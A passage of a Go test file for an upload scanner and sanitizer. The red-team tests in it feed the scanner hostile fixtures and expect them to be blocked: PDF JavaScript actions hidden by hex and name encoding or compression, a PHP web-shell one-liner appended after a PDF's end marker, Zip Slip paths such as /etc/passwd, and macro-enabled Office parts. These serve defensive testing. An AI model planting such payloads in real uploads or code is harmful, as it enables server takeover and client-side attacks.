		if err := os.WriteFile(script, []byte("#!/bin/sh\ncat >/dev/null\necho 'stdin: Win.Trojan.Test FOUND'\nexit 1\n"), 0o755); err != nil {
			t.Fatalf("write mock clamscan: %v", err)
		}
		t.Setenv("PATH", binDir)
		_, err := ScanAndSanitize(ctx, []byte("hello world"), Options{
			Filename:     "hello.txt",
			EnableClamAV: true,
		})
		if !errors.Is(err, ErrBlockedMalwareSignature) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedMalwareSignature)
		}
	})
}

func TestRedTeamHardeningEdgeCases(t *testing.T) {
	ctx := context.Background()

	t.Run("PDF fake stream object smuggling blocked", func(t *testing.T) {
		smuggled := []byte("%PDF-1.7\n1 0 obj << /Length 10 >>\nstream\nhello\nendobj\n2 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n3 0 obj << /Length 2 >>\nstream\nhi\nendstream\nendobj\n%%EOF\n")
		_, err := ScanAndSanitize(ctx, smuggled, Options{Filename: "smuggled.pdf"})
		if !errors.Is(err, ErrBlockedPDFActiveContent) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedPDFActiveContent)
		}
	})

	t.Run("PDF UTF-16BE BOM hex javascript URI blocked", func(t *testing.T) {
		// FEFF + UTF-16BE "javascript:alert(1)"
		pdf := makeMinimalPDF("/S /URI /URI <FEFF006A006100760061007300630072006900700074003A0061006C006500720074002800310029>")
		_, err := ScanAndSanitize(ctx, pdf, Options{Filename: "utf16uri.pdf"})
		if !errors.Is(err, ErrBlockedPDFActiveContent) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedPDFActiveContent)
		}
	})

	t.Run("PDF compressed ObjStm with OpenAction blocked", func(t *testing.T) {
		var zbuf bytes.Buffer
		zw := zlib.NewWriter(&zbuf)
		_, _ = zw.Write([]byte("1 0 << /Type /Catalog /OpenAction 2 0 R >>"))
		_ = zw.Close()
		pdf := append([]byte("%PDF-1.7\n1 0 obj << /Type /ObjStm /Filter /FlateDecode >>\nstream\n"), zbuf.Bytes()...)
		pdf = append(pdf, []byte("\nendstream\nendobj\n%%EOF\n")...)
		_, err := ScanAndSanitize(ctx, pdf, Options{Filename: "objstm.pdf"})
		if !errors.Is(err, ErrBlockedPDFActiveContent) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedPDFActiveContent)
		}
	})

	t.Run("PDF trailing polyglot after EOF blocked", func(t *testing.T) {
		pdf := append(makeMinimalPDF(""), []byte("<?php system($_GET['c']); ?>")...)
		_, err := ScanAndSanitize(ctx, pdf, Options{Filename: "poly.pdf"})
		if !errors.Is(err, ErrBlockedPolyglot) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedPolyglot)
		}
	})

	t.Run("JPEG with APP1 EXIF thumbnail containing FFD9 passes and strips APP1", func(t *testing.T) {
		base := makeCleanJPEG(t, 32, 32, "")
		// APP1 (FF E1) containing a fake EXIF thumbnail (FF D8 ... FF D9) + GPS marker
		app1Data := append([]byte("Exif\x00\x00GPS_SECRET"), []byte{0xFF, 0xD8, 0x01, 0x02, 0xFF, 0xD9}...)
		segLen := len(app1Data) + 2
		var withExif bytes.Buffer
		withExif.Write(base[:2])
		withExif.Write([]byte{0xFF, 0xE1, byte(segLen >> 8), byte(segLen)})
		withExif.Write(app1Data)
		withExif.Write(base[2:])

		res, err := ScanAndSanitize(ctx, withExif.Bytes(), Options{Filename: "camera.jpg"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if !res.Sanitized || bytes.Contains(res.CleanBytes, []byte("GPS_SECRET")) {
			t.Fatalf("expected sanitized JPEG without EXIF, got sanitized=%v", res.Sanitized)
		}
	})

	t.Run("Zip Slip leading slash, backslash, and drive letter blocked", func(t *testing.T) {
		for _, badEntry := range []string{"/etc/passwd", `word\..\evil.txt`, "C:evil.txt"} {
			z := makeCleanDOCX(t, map[string][]byte{badEntry: []byte("x")})
			_, err := ScanAndSanitize(ctx, z, Options{Filename: "slip.docx"})
			if !errors.Is(err, ErrBlockedArchiveBomb) {
				t.Fatalf("entry %q: got err=%v, want %v", badEntry, err, ErrBlockedArchiveBomb)
			}
		}
	})

	t.Run("OOXML activeX binary and macroEnabled Content_Types blocked", func(t *testing.T) {
		z1 := makeCleanDOCX(t, map[string][]byte{"word/activeX/activeX1.bin": []byte("AXDATA")})
		if _, err := ScanAndSanitize(ctx, z1, Options{Filename: "ax.docx"}); !errors.Is(err, ErrBlockedOfficeMacro) {
			t.Fatalf("activeX: got err=%v, want %v", err, ErrBlockedOfficeMacro)
		}

		z2 := makeZip(t, map[string][]byte{
			"[Content_Types].xml": []byte(`<Types><Override ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>`),
			"word/document.xml":   []byte(`<w:document/>`),
		})
		if _, err := ScanAndSanitize(ctx, z2, Options{Filename: "ct.docx"}); !errors.Is(err, ErrBlockedOfficeMacro) {
			t.Fatalf("macroEnabled CT: got err=%v, want %v", err, ErrBlockedOfficeMacro)
		}
	})

	t.Run("Clean XLSX, PPTX, WAV and unsupported binary", func(t *testing.T) {
		xlsx := makeZip(t, map[string][]byte{
			"[Content_Types].xml": []byte(`<Types/>`),
			"xl/workbook.xml":     []byte(`<workbook/>`),
		})
		res, err := ScanAndSanitize(ctx, xlsx, Options{Filename: "budget.xlsx"})
		if err != nil || res.MIME != mimeXLSX {
			t.Fatalf("xlsx: res=%+v err=%v", res, err)
		}

		pptx := makeZip(t, map[string][]byte{
			"[Content_Types].xml":  []byte(`<Types/>`),
			"ppt/presentation.xml": []byte(`<presentation/>`),
		})
		res, err = ScanAndSanitize(ctx, pptx, Options{Filename: "deck.pptx"})
		if err != nil || res.MIME != mimePPTX {
			t.Fatalf("pptx: res=%+v err=%v", res, err)
		}

		// Minimal RIFF WAVE header
		wav := make([]byte, 44)
		copy(wav[0:4], "RIFF")
		binary.LittleEndian.PutUint32(wav[4:8], 36)
		copy(wav[8:12], "WAVE")
		res, err = ScanAndSanitize(ctx, wav, Options{Filename: "voice.wav"})
		if err != nil || res.MIME != "audio/wav" {
			t.Fatalf("wav: res=%+v err=%v", res, err)
		}

		// Random binary rejected fail-closed
		if _, err := ScanAndSanitize(ctx, []byte{0x01, 0x02, 0x03, 0x00, 0xFF, 0xFE}, Options{Filename: "mystery.dat"}); !errors.Is(err, ErrUnsupportedType) {
			t.Fatalf("random binary: got err=%v, want %v", err, ErrUnsupportedType)
		}
	})

	t.Run("Concurrent scan race safety", func(t *testing.T) {
		jpg := makeCleanJPEG(t, 24, 24, "EXIF_RACE")
		pdf := makeMinimalPDF("/Java#53cript 1 0 R")
		docx := makeCleanDOCX(t, nil)

		var wg sync.WaitGroup
		for i := 0; i < 16; i++ {
			wg.Add(1)
			go func(idx int) {
				defer wg.Done()
				switch idx % 3 {
				case 0:
					if res, err := ScanAndSanitize(ctx, jpg, Options{Filename: "p.jpg"}); err != nil || !res.Sanitized {
						t.Errorf("jpg worker %d failed: %v", idx, err)
					}
				case 1:
					if _, err := ScanAndSanitize(ctx, pdf, Options{Filename: "bad.pdf"}); !errors.Is(err, ErrBlockedPDFActiveContent) {
						t.Errorf("pdf worker %d unexpected err: %v", idx, err)
					}
				case 2:
					if _, err := ScanAndSanitize(ctx, docx, Options{Filename: "ok.docx"}); err != nil {
						t.Errorf("docx worker %d failed: %v", idx, err)
					}
				}
			}(i)
		}
		wg.Wait()
	})
}
